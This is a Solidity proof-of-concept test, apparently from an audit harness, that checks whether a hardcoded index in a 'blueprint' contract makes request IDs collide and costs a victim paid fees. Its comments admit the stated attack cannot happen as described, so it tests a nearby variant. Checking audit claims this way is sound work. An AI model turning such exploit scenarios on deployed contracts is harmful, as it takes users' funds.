// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L08_r2 is ExhibitHarness {
    address victim = makeAddr("victim");
    address worker = makeAddr("worker");
    bytes32 pid1 = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
    bytes32 pid2 = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2981);
    string prop = "base64ProposalAAA";
    string url1 = "https://server1.example";
    string url2 = "https://server2.example";

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        _victim(victim);
        _attacker(worker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
    }

    function exploit() internal override {
        _setup();

        // Request 1: victim pays 100e18
        vm.prank(victim);
        bytes32 rid1 = blueprint.createAgentWithToken(pid1, prop, address(0), url1, address(mockToken));

        // Claimed attack: second createAgent same block, same proposal, different serverURL.
        // Same projectId is impossible (newProject modifier reverts), so closest realistic
        // variant: fresh projectId, same block, same user, same proposal, different serverURL.
        vm.prank(victim);
        bytes32 rid2 = blueprint.createAgentWithToken(pid2, prop, address(0), url2, address(mockToken));

        // Claim: index hardcoded to 0 makes requestIDs collide so rid1 is overwritten/lost.
        assertTrue(rid1 == rid2, "requestIDs distinct -> no overwrite, no lost fees");

        // Worker tries to finalize request 1; claim says it is lost despite fees paid.
        vm.prank(worker);
        (bool okPick,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid1, rid1)
        );
        vm.prank(worker);
        (bool okProof,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitProofOfDeployment.selector, pid1, rid1, "proof1")
        );
        assertTrue(!(okPick || okProof), "request 1 still finalizable -> fees not lost");

        assertEq(mockToken.balanceOf(victim), 800e18, "victim did not lose fee for overwritten request");
    }
}

